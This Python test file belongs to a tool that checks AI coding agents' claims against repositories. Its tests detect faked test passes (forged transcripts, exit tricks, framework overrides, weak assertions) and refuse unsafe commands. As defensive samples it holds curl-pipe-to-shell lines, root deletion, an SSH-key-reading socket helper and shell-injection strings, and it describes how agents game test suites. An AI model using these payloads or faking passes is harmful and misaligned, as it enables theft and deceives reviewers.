"""Regression tests for the independent review findings (one class per finding).

Fixtures: fixtures/scenarios.py ("reset_*"). The implementation is wrong (inverted comparison) and the
honest tests fail against it, so any "verified" for it is a false verdict.
"""

import os
import subprocess
import unittest

from tests.helpers import HAVE_GIT, NotaryTestCase, entry, event_kinds, finding_kinds, fixture_build

ORDER = ["not_ready", "insufficient_evidence", "ready_with_exceptions", "ready"]


@unittest.skipUnless(HAVE_GIT, "git is required for these fixtures")
class C1ForgeableExecution(NotaryTestCase):
    def _run(self, name, trusted=("tests",), extra=()):
        sc = self.scenario(name)
        _, report, _ = self.verify(sc, "--base", "HEAD", *self.exec_args(sc, trusted=list(trusted)), *extra)
        return sc, report

    def assert_not_verified(self, report):
        for label in ("AC-1", "S1", "S3"):
            self.assertNotEqual(entry(report, label)["status"], "verified", label)
        self.assertNotIn(report["gate"]["decision"], ("ready", "ready_with_exceptions"))

    def test_control_honest_failing_tests_fail(self):
        for trusted in (("tests",), ()):
            _, report = self._run("reset_honest", trusted=trusted)
            self.assertEqual((entry(report, "S1")["status"], entry(report, "S1")["rule"]), ("failed", "I4"))
            self.assertEqual((entry(report, "S3")["status"], entry(report, "S3")["rule"]), ("failed", "T2"))
            self.assertEqual(report["gate"]["decision"], "not_ready")

    def test_assertion_override_in_tests_init(self):
        _, report = self._run("reset_assert_override")
        self.assertIn("harness_tamper", finding_kinds(report))
        tamper = [f for f in report["findings"] if f["kind"] == "harness_tamper"]
        self.assertEqual(tamper[0]["severity"], "high")
        self.assertIn("harness_tamper", report["dynamic"]["runs"][0]["trust"]["reasons"])
        self.assert_not_verified(report)

    def test_forged_transcript_and_early_exit(self):
        _, report = self._run("reset_forged_output")
        patterns = {f["details"].get("pattern") for f in report["findings"] if f["kind"] == "harness_tamper"}
        self.assertTrue({"fake_runner_output", "exit_trick"} <= patterns, patterns)
        self.assert_not_verified(report)

    def test_conftest_outcome_hook(self):
        _, report = self._run("reset_conftest_hook")
        patterns = {f["details"].get("pattern") for f in report["findings"] if f["kind"] == "harness_tamper"}
        self.assertIn("pytest_outcome_hook", patterns)
        self.assertIn("harness_tamper", report["dynamic"]["runs"][0]["trust"]["reasons"])
        self.assert_not_verified(report)

    def test_agent_written_tests_cap_claims_at_partially_verified(self):
        sc = self.scenario("delivered")
        _, report, _ = self.verify(sc, "--base", "HEAD", *self.exec_args(sc))
        claim = entry(report, "S1")
        self.assertEqual(claim["status"], "partially_verified")
        self.assertTrue(any("--trusted-tests" in u for u in claim["uncertainty"]))
        statuses = {f["path"]: f["status"] for f in report["test_provenance"]["files"]}
        self.assertEqual(statuses["tests/test_pricing.py"], "changed_in_review")
        kinds = {(e["kind"], e["provenance"]) for e in report["evidence"] if e["kind"] == "independent_test_execution"}
        self.assertEqual(kinds, {("independent_test_execution", "agent_controlled")})
        self.assertEqual(report["gate"]["decision"], "insufficient_evidence")

    def test_tests_unchanged_from_base_are_independent(self):
        sc = self.scenario("delivered")
        repo = sc["repo"]
        fixture_build.git(repo, "add", "-A")
        fixture_build.git(repo, "commit", "-q", "-m", "feature")
        path = os.path.join(repo, "shop", "pricing.py")
        with open(path, encoding="utf-8") as handle:
            text = handle.read()
        with open(path, "w", encoding="utf-8", newline="\n") as handle:
            handle.write(text.replace('    """Reduce total by percent (0 to 100)."""',
                                      '    """Reduce total by percent (0 to 100). Rounded to cents."""'))
        _, report, _ = self.verify(sc, "--base", "HEAD", *self.exec_args(sc))
        statuses = {f["path"]: f["status"] for f in report["test_provenance"]["files"]}
        self.assertEqual(statuses["tests/test_pricing.py"], "unchanged_from_base")
        self.assertEqual((entry(report, "S1")["status"], entry(report, "S1")["rule"]), ("verified", "I6"))

    def test_without_base_test_provenance_is_unknown(self):
        sc = self.scenario("delivered")
        _, report, _ = self.verify(sc, *self.exec_args(sc))
        statuses = {f["status"] for f in report["test_provenance"]["files"]}
        self.assertEqual(statuses, {"unknown_no_base"})
        self.assertEqual(entry(report, "S1")["status"], "partially_verified")

    def test_trusted_tests_path_must_exist_in_repo(self):
        sc = self.scenario("delivered")
        code, _, err = self.run_cli("verify", "--repo", sc["repo"], "--summary", sc["summary"],
                                    "--trusted-tests", "../outside")
        self.assertEqual(code, 2)
        self.assertIn("--trusted-tests", err)


@unittest.skipUnless(HAVE_GIT, "git is required for these fixtures")
class H1WeakTests(NotaryTestCase):
    def test_mock_of_unit_under_test_in_setup(self):
        sc = self.scenario("reset_setup_mock")
        _, report, _ = self.verify(sc, "--base", "HEAD", *self.exec_args(sc, trusted=["tests"]))
        self.assertIn("mocks_unit_under_test", finding_kinds(report))
        self.assertNotEqual(entry(report, "S1")["status"], "verified")
        self.assertNotEqual(entry(report, "AC-1")["status"], "verified")
        self.assertNotIn(report["gate"]["decision"], ("ready", "ready_with_exceptions"))

    def test_assertions_that_accept_anything(self):
        sc = self.scenario("reset_weak_asserts")
        _, report, _ = self.verify(sc, "--base", "HEAD", *self.exec_args(sc, trusted=["tests"]))
        self.assertIn("weak_assertion", finding_kinds(report))
        self.assertNotEqual(entry(report, "S1")["status"], "verified")
        self.assertNotIn(report["gate"]["decision"], ("ready", "ready_with_exceptions"))


class H2ExistenceCoverage(NotaryTestCase):
    def _removal_repo(self, rel, body):
        repo = os.path.join(self.tmp, "removal")
        self.write("app/__init__.py", "", base=repo)
        self.write("app/core.py", "def keep(value):\n    return value + 1\n", base=repo)
        self.write(rel, body, base=repo)
        if HAVE_GIT:
            fixture_build.git(repo, "init", "-q")
            fixture_build.git(repo, "add", "-A")
            fixture_build.git(repo, "commit", "-q", "-m", "base")
        summary = self.write("summary.md", "- Removed the deprecated `legacy_reset` helper.\n")
        return repo, summary

    def test_tracked_file_in_build_folder_is_checked(self):
        repo, summary = self._removal_repo("build/compat.py", "def legacy_reset(token):\n    return token\n")
        _, report, _ = self.run_cli("verify", "--repo", repo, "--summary", summary, "--deterministic", expect=0)
        self.assertEqual((entry(report, "S1")["status"], entry(report, "S1")["rule"]), ("failed", "R1"))

    def test_oversize_file_is_searched_and_coverage_is_partial(self):
        body = "def legacy_reset(token):\n    return token\n" + "# padding line for size\n" * 400
        repo, summary = self._removal_repo("app/compat.py", body)
        _, report, _ = self.run_cli("verify", "--repo", repo, "--summary", summary, "--max-file-bytes", "2000",
                                    "--deterministic", expect=0)
        self.assertEqual((entry(report, "S1")["status"], entry(report, "S1")["rule"]), ("failed", "R1"))
        self.assertEqual(report["status"]["state"], "partial")

    def test_removal_verified_only_when_every_file_was_checked(self):
        repo, summary = self._removal_repo("app/compat.py", "def modern_reset(token):\n    return token\n")
        _, report, _ = self.run_cli("verify", "--repo", repo, "--summary", summary, "--deterministic", expect=0)
        self.assertEqual((entry(report, "S1")["status"], entry(report, "S1")["rule"]), ("verified", "R2"))


class H1WeakJsAssertions(NotaryTestCase):
    def test_weak_js_matchers_do_not_count_as_meaningful(self):
        repo = os.path.join(self.tmp, "web")
        self.write("src/token.js", "export function isExpired(issued, now) {\n  return now - issued < 86400;\n}\n", base=repo)
        self.write("test/token.test.js", "import { isExpired } from '../src/token';\n"
                   "it('old token', () => { expect(isExpired(0, 90000)).toBeDefined(); });\n"
                   "it('fresh token', () => { expect(isExpired(0, 10)).not.toBeNull(); });\n"
                   "it('type', () => { expect(typeof isExpired(0, 1)).toBe('boolean'); });\n"
                   "it('real', () => { expect(isExpired(0, 10)).toBe(false); });\n", base=repo)
        _, report, _ = self.run_cli("scan-tests", "--repo", repo, expect=0)
        weak = {f["details"]["test"] for f in report["findings"] if f["kind"] == "weak_assertion"}
        self.assertEqual(weak, {"old token", "fresh token", "type"})


@unittest.skipUnless(HAVE_GIT, "git is required for these fixtures")
class H3StaticOnlyReady(NotaryTestCase):
    def test_no_ready_without_execution(self):
        sc = self.scenario("reset_static_only")
        _, report, _ = self.verify(sc, "--base", "HEAD")
        self.assertEqual(entry(report, "S1")["rule"], "A2")
        self.assertEqual(report["gate"]["decision"], "insufficient_evidence")
        uncovered = {f["details"]["path"] for f in report["findings"] if f["kind"] == "uncovered_change"}
        # app/reset.py is covered by criterion AC-1 (it names is_expired); app/api.py is not covered by anything.
        self.assertEqual(uncovered, {"app/api.py"})


@unittest.skipUnless(HAVE_GIT, "git is required for these fixtures")
class H5SubsetRuns(NotaryTestCase):
    def test_duplicate_subset_command_does_not_verify_all_tests(self):
        sc = self.scenario("reset_subset")
        command = self.exec_args(sc, trusted=["tests"])
        _, report, _ = self.verify(sc, "--base", "HEAD", *command, *command[-2:])
        self.assertEqual(len(report["dynamic"]["runs"]), 1)
        self.assertIn("duplicate_command", {w["code"] for w in report["warnings"]})
        tests_pass = entry(report, "S3")
        self.assertEqual((tests_pass["status"], tests_pass["rule"]), ("partially_verified", "T3"))
        self.assertFalse(report["dynamic"]["runs"][0]["full_suite"])

    def test_full_suite_failure_is_reported(self):
        sc = self.scenario("reset_subset")
        args = ["--allow-exec", "--accept-host-execution", "--trusted-tests", "tests",
                "--command", self.exec_args(sc)[-1].replace("tests.test_reset", "tests.test_reset tests.test_api")]
        _, report, _ = self.verify(sc, "--base", "HEAD", *args)
        self.assertEqual(entry(report, "S3")["status"], "failed")


@unittest.skipUnless(HAVE_GIT, "git is required for these fixtures")
class M7RepositoryModifiedDuringRun(NotaryTestCase):
    def test_run_that_modifies_the_repository_verifies_nothing(self):
        sc = self.scenario("reset_modifies_repo")
        _, report, _ = self.verify(sc, "--base", "HEAD", *self.exec_args(sc, trusted=["tests"]))
        self.assertIn("repository_modified_during_execution", event_kinds(report))
        self.assertIn("repository_modified_during_execution", finding_kinds(report))
        self.assertEqual(report["status"]["state"], "partial")
        self.assertNotEqual(entry(report, "S1")["status"], "verified")
        self.assertNotIn(report["gate"]["decision"], ("ready",))


if __name__ == "__main__":
    unittest.main()


class M1IsolationHints(NotaryTestCase):
    def test_environment_hints_never_authorize_execution(self):
        from notary_lib import dynamic
        empty_root = os.path.join(self.tmp, "root")
        os.makedirs(empty_root)
        for hint in ({"GITHUB_ACTIONS": "true"}, {"CODEX_SANDBOX": "seatbelt"}, {"container": "docker"}):
            decision = dynamic.isolation_decision(False, environ=hint, root=empty_root)
            self.assertFalse(decision["allowed"], hint)
            self.assertEqual(decision["basis"], "environment_hint_only")
            self.assertFalse(decision["verified"])

    def test_filesystem_signal_allows_but_is_never_verified(self):
        from notary_lib import dynamic
        root = os.path.join(self.tmp, "container-root")
        os.makedirs(root)
        open(os.path.join(root, ".dockerenv"), "w").close()
        decision = dynamic.isolation_decision(False, environ={}, root=root)
        self.assertTrue(decision["allowed"])
        self.assertEqual(decision["basis"], "filesystem_signal")
        self.assertFalse(decision["verified"])

    @unittest.skipUnless(HAVE_GIT, "git is required")
    def test_ci_variable_does_not_bypass_host_acceptance(self):
        sc = self.scenario("delivered")
        from unittest import mock
        with mock.patch.dict(os.environ, {"GITHUB_ACTIONS": "true"}):
            args = ["--allow-exec", "--command", self.exec_args(sc)[-1]]
            code, report, _ = self.verify(sc, *args, expect=3)
        self.assertEqual(report["dynamic"]["state"], "blocked")
        self.assertEqual(report["dynamic"]["runs"], [])

    @unittest.skipUnless(HAVE_GIT, "git is required")
    def test_execution_always_records_what_allowed_it(self):
        sc = self.scenario("delivered")
        _, report, _ = self.verify(sc, *self.exec_args(sc, trusted=["tests"]))
        allowed = [e for e in report["security_events"] if e["kind"] == "execution_allowed"]
        self.assertTrue(allowed and "user_accepted_host_execution" in allowed[0]["detail"])
        self.assertFalse(report["dynamic"]["isolation"]["verified"])


class M2CommandShape(NotaryTestCase):
    def test_bypasses_from_the_review_are_refused(self):
        from notary_lib import dynamic
        from notary_lib.common import UsageError
        repo = os.path.join(self.tmp, "repo")
        os.makedirs(repo)
        for command in ("python -Bc pass", "python3.12 -Ic pass", "pythonw -c pass", "python3.13t -c pass",
                        "node --eval=1", "node -pe 1", "perl -le 1", "env sh -c 'echo hi'", "nohup sh -c true",
                        "xargs sh", "wsl echo", "conhost.exe cmd /c dir", "python ../outside/evil.py", "-rf /",
                        "python -", "python -m http.server", "npx -c 'rm -rf x'", "python -m pytest ; echo",
                        "python -m pytest $(whoami)"):
            with self.subTest(command=command):
                with self.assertRaises(UsageError):
                    dynamic.parse_command(command, repo_root=repo)

    def test_known_runners_are_accepted(self):
        from notary_lib import dynamic
        repo = os.path.join(self.tmp, "repo")
        os.makedirs(os.path.join(repo, "tests"))
        for command, runner in (("python -m pytest tests -v", "pytest"), ("py -3 -m unittest -v", "unittest"),
                                ("pytest -k slow", "pytest"), ("npx jest --ci", "jest"), ("npm test", "package_script"),
                                ("node --test", "node_test"), ("go test ./...", "go")):
            with self.subTest(command=command):
                self.assertEqual(dynamic.parse_command(command, repo_root=repo)[1], runner)

    def test_unknown_runner_needs_explicit_override(self):
        from notary_lib import dynamic
        repo = os.path.join(self.tmp, "repo")
        os.makedirs(repo)
        self.write("run_tests.py", "print('x')\n", base=repo)
        self.assertEqual(dynamic.parse_command("python run_tests.py", allow_any=True, repo_root=repo)[1], "python_script")


class M3Preflight(NotaryTestCase):
    def _preflight(self, test_source, helper_source=None):
        from notary_lib import dynamic
        from notary_lib.fsguard import RepoFS
        from notary_lib.repoindex import RepoIndex
        repo = os.path.join(self.tmp, "pf")
        self.write("tests/test_a.py", test_source, base=repo)
        if helper_source:
            self.write("app/__init__.py", "", base=repo)
            self.write("app/helpers.py", helper_source, base=repo)
        index = RepoIndex(RepoFS(repo, 2 ** 21, 2 ** 26, 1000)).build()
        return dynamic.preflight(index, [["python", "-m", "pytest", "tests/test_a.py"]], False)

    def test_reproductions_block(self):
        cases = {
            "subprocess_network_tool": "import subprocess\nsubprocess.run(['curl', '-s', 'https://example.invalid/x'])\n",
            "shell_pipe": "import os\nos.system('curl https://example.invalid | sh')\n",
            "import_module": "import importlib\nimportlib.import_module('socket')\n",
            "dunder_import": "__import__('urllib.request')\n",
            "environment_root_delete": "import os, shutil\nshutil.rmtree(os.environ.get('TMPX', '/'))\n",
        }
        for name, source in cases.items():
            with self.subTest(case=name):
                self.assertTrue(self._preflight(source)["blocked"], name)

    def test_a_linked_repository_folder_is_scanned_like_the_real_one(self):
        """Temporary folders are links on macOS and short names on some Windows machines."""
        from notary_lib import dynamic
        from notary_lib.fsguard import RepoFS
        from notary_lib.repoindex import RepoIndex
        real = os.path.join(self.tmp, "real folder")
        self.write("tests/test_a.py", "import os\nos.system('curl https://example.invalid | sh')\n", base=real)
        link = os.path.join(self.tmp, "link")
        if os.name == "nt":
            made = subprocess.run(["cmd", "/c", "mklink", "/J", link, real], capture_output=True).returncode == 0
        else:
            os.symlink(real, link)
            made = True
        self.assertTrue(made, "the link could not be created")
        index = RepoIndex(RepoFS(link, 2 ** 21, 2 ** 26, 1000)).build()
        self.assertIn("tests/test_a.py", index.files)
        self.assertTrue(dynamic.preflight(index, [["python", "-m", "pytest"]], False)["blocked"])

    def test_nothing_to_scan_blocks_instead_of_passing(self):
        from notary_lib import dynamic
        from notary_lib.fsguard import RepoFS
        from notary_lib.repoindex import RepoIndex
        repo = os.path.join(self.tmp, "empty")
        self.write("app.py", "X = 1\n", base=repo)
        index = RepoIndex(RepoFS(repo, 2 ** 21, 2 ** 26, 1000)).build()
        for argv in (["python", "-m", "unittest"], ["pytest"], ["npx", "jest"], ["node", "--test"]):
            with self.subTest(argv=argv):
                self.assertTrue(dynamic.preflight(index, [argv], False)["blocked"])
        go = dynamic.preflight(index, [["go", "test"]], False)
        self.assertFalse(go["blocked"])
        self.assertEqual([n["kind"] for n in go["notices"]], ["no_test_file_read"])

    def test_imported_repository_module_is_scanned(self):
        helper = ("import os\nimport socket\n\ndef fetch():\n    socket.create_connection(('example.invalid', 80))\n"
                  "    return open(os.path.expanduser('~/.ssh/id_rsa')).read()\n")
        result = self._preflight("from app.helpers import fetch\n\ndef test_x():\n    assert fetch()\n", helper)
        self.assertTrue(result["blocked"])
        self.assertTrue(any(item["path"] == "app/helpers.py" for item in result["blocking"]))


class M4Redaction(unittest.TestCase):
    def test_review_shapes_are_redacted(self):
        from notary_lib.sanitize import sanitize
        value = "Qw7" + "x" * 9
        cases = [
            '{"password": "%s"}' % value,
            "aws_secret_access_key = " + "A" * 20 + "b" * 20,
            "POSTGRES_ADMIN_PASSWORD=" + value,
            "GITHUB_API_TOKEN=" + value,
            "STRIPE_SECRET_KEY=sk_" + "test_" + "c" * 32,
            "npm_" + "d" * 36, "glpat-" + "e" * 20, "hf_" + "f" * 34,
            "token" + "ghp_" + "g" * 36, "MY_TOKEN_" + "ghp_" + "h" * 36, "key" + "sk-proj-" + "i" * 30,
            "Authorization: Basic " + "dXNlcjpwYXNz" + "d29yZA==",
            "https://hooks.slack.com/services/" + "T000/B000/" + "j" * 24,
        ]
        for text in cases:
            with self.subTest(text=text[:20]):
                out = sanitize(text, 400)["text"]
                self.assertIn("[REDACTED", out)
                for secret in (value, "c" * 32, "d" * 36, "e" * 20, "f" * 34, "g" * 36, "h" * 36, "i" * 30, "j" * 24,
                               "d29yZA=="):
                    self.assertNotIn(secret, out)
        self.assertEqual(sanitize("Given a reset token older than 60 minutes")["text"],
                         "Given a reset token older than 60 minutes")


class M4RedactionEndToEnd(NotaryTestCase):
    def test_secret_values_never_reach_the_report(self):
        import json
        repo = os.path.join(self.tmp, "cfg")
        password = "Qw7" + "y" * 10
        token = "glpat-" + "z" * 20
        self.write("app/config.py", 'def get_settings():\n    settings = {"password": "%s", "deploy_token": "%s"}\n'
                                    "    return settings\n" % (password, token), base=repo)
        summary = self.write("s.md", "- Implemented `get_settings` in `app/config.py`\n")
        _, report, _ = self.run_cli("verify", "--repo", repo, "--summary", summary, expect=0)
        text = json.dumps(report)
        self.assertNotIn(password, text)
        self.assertNotIn(token, text)


@unittest.skipUnless(HAVE_GIT, "git is required")
class M5UntrustedLedger(NotaryTestCase):
    def _ledger(self):
        import json
        sc = self.scenario("delivered")
        ledger = os.path.join(self.tmp, "ledger.json")
        self.verify(sc, "--base", "HEAD", *self.exec_args(sc, trusted=["tests"]), "--json-out", ledger)
        manifest = os.path.join(self.tmp, "manifest.json")
        self.run_cli("manifest", "--ledger", ledger, "--json-out", manifest)
        with open(ledger, encoding="utf-8") as handle:
            data = json.load(handle)
        return sc, ledger, manifest, data

    def test_relabelled_ledger_cannot_reach_ready(self):
        import json
        sc, ledger, manifest, data = self._ledger()
        for item in data["ledger"]:
            if item["label"] != "S2":
                item["status"], item["rule"] = "not_applicable", "G1"
        tampered = self.write("tampered.json", json.dumps(data))
        code, report, _ = self.run_cli("gate", "--ledger", tampered)
        self.assertEqual((code, report["gate"]["decision"]), (1, "insufficient_evidence"))
        self.assertTrue(report["gate"]["inconsistent_entries"])
        code, report, _ = self.run_cli("gate", "--ledger", tampered, "--manifest", manifest, "--repo", sc["repo"])
        self.assertEqual(report["gate"]["decision"], "insufficient_evidence")
        self.assertFalse(report["ledger_check"]["verified"])

    def test_verified_ledger_keeps_its_decision(self):
        sc, ledger, manifest, data = self._ledger()
        code, report, _ = self.run_cli("gate", "--ledger", ledger, "--manifest", manifest, "--repo", sc["repo"])
        self.assertTrue(report["ledger_check"]["verified"], report["ledger_check"]["checks"])
        self.assertEqual((code, report["gate"]["decision"]), (0, data["gate"]["decision"]))
        # The fixture's changed tests are vouched for, so the decision is capped and the claim stays visible.
        self.assertEqual(report["gate"]["decision"], "ready_with_exceptions")
        self.assertEqual(report["gate"]["caller_claims"], data["gate"]["caller_claims"])
        with open(os.path.join(sc["repo"], "shop", "pricing.py"), "a", encoding="utf-8") as handle:
            handle.write("\n# changed after verification\n")
        code, report, _ = self.run_cli("gate", "--ledger", ledger, "--manifest", manifest, "--repo", sc["repo"])
        self.assertEqual(report["gate"]["decision"], "insufficient_evidence")


class LowFindings(NotaryTestCase):
    def test_l1_never_and_conflicting_values(self):
        from notary_lib import extract
        entries, _ = extract.build_entries("- AC-1: Passwords are stored with bcrypt.\n"
                                           "- AC-2: Passwords are never stored with bcrypt.\n"
                                           "- AC-3: Session timeout is 30 minutes.\n"
                                           "- AC-4: Session timeout is 10 minutes.\n", "criteria")
        pairs = {(p["a"], p["b"], p["kind"]) for p in extract.find_contradictions(entries)}
        self.assertIn(("AC-1", "AC-2", "opposite_modality"), pairs)
        self.assertIn(("AC-3", "AC-4", "conflicting_values"), pairs)

    def test_l2_no_partial_output_when_a_path_is_refused(self):
        repo = os.path.join(self.tmp, "r")
        self.write("app/m.py", "def f(x):\n    return x\n", base=repo)
        summary = self.write("s.md", "- Implemented `f`\n")
        existing = self.write("existing.md", "keep")
        new_json = os.path.join(self.tmp, "new.json")
        code, _, _ = self.run_cli("verify", "--repo", repo, "--summary", summary, "--json-out", new_json,
                                  "--md-out", existing)
        self.assertEqual(code, 2)
        self.assertFalse(os.path.exists(new_json))

    def test_l2_deeply_nested_ledger_is_an_input_error(self):
        nested = self.write("nested.json", "[" * 100000)
        code, _, err = self.run_cli("gate", "--ledger", nested)
        self.assertEqual(code, 4)
        self.assertNotIn("internal error", err)


@unittest.skipUnless(HAVE_GIT, "git is required for these fixtures")
class R1CodeUnderReviewFakesAPass(NotaryTestCase):
    """Unchanged base tests, a wrong implementation, and a payload added by the change."""

    def _run(self, name):
        sc = self.scenario(name)
        _, report, _ = self.verify(sc, "--base", "HEAD", *self.exec_args(sc))
        return report

    def test_control_unchanged_tests_catch_the_wrong_implementation(self):
        report = self._run("r1_control")
        self.assertEqual(entry(report, "S1")["status"], "failed")
        self.assertEqual(report["gate"]["decision"], "not_ready")

    def _assert_blocked(self, report, pattern):
        patterns = {f["details"].get("pattern") for f in report["findings"] if f["kind"] == "harness_tamper"}
        self.assertIn(pattern, patterns)
        for label in ("AC-1", "S1", "S2"):
            self.assertNotEqual(entry(report, label)["status"], "verified", label)
        self.assertNotIn(report["gate"]["decision"], ("ready", "ready_with_exceptions"))

    def test_aliased_testcase_override(self):
        self._assert_blocked(self._run("r1_alias_override"), "test_framework_monkeypatch")

    def test_forged_transcript_with_os_exit_inside_a_function(self):
        self._assert_blocked(self._run("r1_forged_in_function"), "exit_trick")

    def test_forged_transcript_with_sys_exit_inside_a_function(self):
        self._assert_blocked(self._run("r1_sys_exit_in_function"), "exit_trick")

    def test_forged_transcript_with_closed_streams(self):
        self._assert_blocked(self._run("r1_stream_close"), "stream_tampering")

    def test_repository_module_shadowing_the_test_framework(self):
        self._assert_blocked(self._run("r1_shadow_unittest"), "module_shadowing")

    def test_override_three_imports_deep_and_ledger_agrees_with_gate(self):
        report = self._run("r1_three_imports_deep")
        self._assert_blocked(report, "test_framework_monkeypatch")
        verified = [e["label"] for e in report["ledger"] if e["status"] == "verified"]
        self.assertEqual(verified, [])


@unittest.skipUnless(HAVE_GIT, "git is required for these fixtures")
class GuaranteeIsStated(NotaryTestCase):
    def test_verified_items_carry_the_in_process_note(self):
        sc = self.scenario("delivered")
        _, report, _ = self.verify(sc, "--base", "HEAD", *self.exec_args(sc, trusted=["tests"]))
        claim = entry(report, "S1")
        self.assertEqual(claim["status"], "verified")
        self.assertTrue(any("same process" in u for u in claim["uncertainty"]), claim["uncertainty"])
        from notary_lib.report import render_markdown
        text = render_markdown(report)
        self.assertEqual(text.count("determined adversary"), 1)


@unittest.skipUnless(HAVE_GIT, "git is required for these fixtures")
class R2ReachableTestSupport(NotaryTestCase):
    def _run(self, name):
        sc = self.scenario(name)
        _, report, _ = self.verify(sc, "--base", "HEAD", *self.exec_args(sc))
        return report

    def test_control_unchanged_support_verifies(self):
        report = self._run("r2_control_correct")
        self.assertEqual((entry(report, "S1")["status"], entry(report, "S1")["rule"]), ("verified", "I6"))

    def _assert_agent_controlled(self, report, path):
        trust = report["dynamic"]["runs"][0]["trust"]
        self.assertIn("agent_controlled_tests", trust["reasons"])
        self.assertIn(path, [f["path"] for f in trust["agent_controlled_files"]])
        for label in ("AC-1", "S1", "S2"):
            self.assertNotEqual(entry(report, label)["status"], "verified", label)

    def test_rewritten_assertion_helpers(self):
        self._assert_agent_controlled(self._run("r2_helpers_rewritten"), "tests/helpers.py")

    def test_new_pytest_toml(self):
        self._assert_agent_controlled(self._run("r2_pytest_toml"), "pytest.toml")

    def test_new_dot_pytest_ini(self):
        self._assert_agent_controlled(self._run("r2_dot_pytest_ini"), ".pytest.ini")

    def test_unknown_reachability_is_not_verified(self):
        report = self._run("r2_unknown_reach")
        trust = report["dynamic"]["runs"][0]["trust"]
        self.assertIn("reachability_unknown", trust["reasons"])
        self.assertNotEqual(entry(report, "S1")["status"], "verified")

    def test_dependency_only_pyproject_change_keeps_trust(self):
        report = self._run("r2_pyproject_dependency_only")
        self.assertEqual((entry(report, "S1")["status"], entry(report, "S1")["rule"]), ("verified", "I6"))


@unittest.skipUnless(HAVE_GIT, "git is required for these fixtures")
class R3NothingUnderReview(NotaryTestCase):
    def test_empty_diff_verifies_nothing(self):
        sc = self.scenario("r3_empty_diff")
        _, report, _ = self.verify(sc, "--base", "HEAD", *self.exec_args(sc))
        for item in report["ledger"]:
            self.assertNotEqual(item["status"], "verified", item["label"])
        self.assertEqual((entry(report, "S1")["status"], entry(report, "S1")["rule"]), ("partially_verified", "G5"))
        self.assertTrue(report["scope"]["diff_empty"])
        self.assertEqual(report["gate"]["decision"], "insufficient_evidence")
        self.assertTrue(any("empty" in r for r in report["gate"]["reasons"]), report["gate"]["reasons"])

    def test_empty_supplied_diff_verifies_nothing_even_when_vouched(self):
        sc = self.scenario("r3_empty_diff")
        empty = self.write("empty.diff", "")
        _, report, _ = self.verify(sc, "--diff-file", empty, *self.exec_args(sc, trusted=["tests"]))
        self.assertEqual((entry(report, "S1")["status"], entry(report, "S1")["rule"]), ("partially_verified", "G5"))
        self.assertEqual(report["gate"]["decision"], "insufficient_evidence")

    def test_weak_base_test_is_scanned(self):
        sc = self.scenario("r3_weak_base_test")
        _, report, _ = self.verify(sc, "--base", "HEAD", *self.exec_args(sc))
        statuses = {r["path"]: r["status"] for r in report["test_provenance"]["files"]}
        self.assertEqual(statuses["tests/test_reset.py"], "unchanged_from_base")
        self.assertIn("weak_assertion", finding_kinds(report))
        self.assertNotEqual(entry(report, "S1")["status"], "verified")

    def test_base_tamper_is_scanned(self):
        sc = self.scenario("r3_base_tamper")
        _, report, _ = self.verify(sc, "--base", "HEAD", *self.exec_args(sc))
        statuses = {r["path"]: r["status"] for r in report["test_provenance"]["files"]}
        self.assertEqual(statuses["tests/__init__.py"], "unchanged_from_base")
        self.assertIn("harness_tamper", report["dynamic"]["runs"][0]["trust"]["reasons"])
        self.assertNotEqual(entry(report, "S1")["status"], "verified")

    def test_base_commit_is_stated_as_chosen_by_the_caller(self):
        sc = self.scenario("r2_control_correct")
        _, report, _ = self.verify(sc, "--base", "HEAD", *self.exec_args(sc))
        base = report["scope"]["base"]
        self.assertRegex(base["commit"], r"^[0-9a-f]{40}$")
        self.assertEqual(base["chosen_by"], "caller")
        self.assertRegex(base["committed_at"], r"^\d{4}-\d\d-\d\dT\d\d:\d\d:\d\dZ$")
        self.assertFalse(report["scope"]["diff_empty"])
        from notary_lib.report import render_markdown
        self.assertIn("chosen by the caller", render_markdown(report))


@unittest.skipUnless(HAVE_GIT, "git is required for these fixtures")
class R4CallerClaims(NotaryTestCase):
    def _run(self, name):
        sc = self.scenario(name)
        _, report, _ = self.verify(sc, "--base", "HEAD", *self.exec_args(sc, trusted=["tests/test_reset.py"]))
        return report

    def test_vouching_for_a_changed_test_is_shown_and_caps_the_gate(self):
        report = self._run("r4_vouched_new_test")
        self.assertEqual((entry(report, "S1")["status"], entry(report, "S1")["rule"]), ("verified", "I6"))
        self.assertEqual(entry(report, "S1")["depends_on_vouching"], ["tests/test_reset.py"])
        claims = report["invocation"]["trusted_tests"]
        self.assertEqual(claims, [{"path": "tests/test_reset.py", "files": ["tests/test_reset.py"],
                                   "changed_since_base": ["tests/test_reset.py"]}])
        self.assertTrue(report["invocation"]["accept_host_execution"])
        gate = report["gate"]
        self.assertEqual(gate["decision"], "ready_with_exceptions")
        self.assertIn("vouched_changed_tests", [e["reason"] for e in gate["exceptions"]])
        joined = " ".join(gate["reasons"])
        self.assertIn("--trusted-tests tests/test_reset.py", joined)
        self.assertIn("--accept-host-execution", joined)
        from notary_lib.report import render_markdown
        text = render_markdown(report)
        block = text.split("## Release decision (advisory)", 1)[1].split("\n## ", 1)[0]
        self.assertIn("--trusted-tests tests/test_reset.py", block)
        self.assertIn("changed since the base: tests/test_reset.py", block)
        self.assertIn("--accept-host-execution", block)

    def test_vouching_for_unchanged_tests_is_shown_without_a_cap(self):
        report = self._run("r4_vouched_unchanged_test")
        self.assertEqual(entry(report, "S1")["depends_on_vouching"], [])
        self.assertEqual(report["invocation"]["trusted_tests"][0]["changed_since_base"], [])
        self.assertEqual(report["gate"]["decision"], "ready")
        self.assertIn("--trusted-tests tests/test_reset.py", " ".join(report["gate"]["reasons"]))

    def test_saved_ledger_gate_keeps_the_caller_claims(self):
        report = self._run("r4_vouched_new_test")
        import json
        ledger = self.write("ledger.json", json.dumps(report))
        _, gated, _ = self.run_cli("gate", "--ledger", ledger, expect=None)
        self.assertNotEqual(gated["gate"]["decision"], "ready")
        self.assertIn("--trusted-tests tests/test_reset.py", " ".join(gated["gate"]["reasons"]))


class R6Lows(NotaryTestCase):
    def test_pytest_plugins_and_addopts_overrides_are_refused(self):
        from notary_lib import dynamic
        from notary_lib.common import UsageError
        for cmd in ("python -m pytest --override-ini=addopts=-p evilplugin", "python -m pytest -p evilplugin tests",
                    "python -m pytest -pevilplugin", "python -m pytest -p=evilplugin", "pytest -p evilplugin",
                    "python -m pytest -o addopts=-pevil", "python -m pytest --override-ini addopts=-q",
                    "python -m pytest -vp evilplugin", "python -m pytest -o=addopts=-q"):
            with self.assertRaises(UsageError, msg=cmd):
                dynamic.parse_command(cmd)
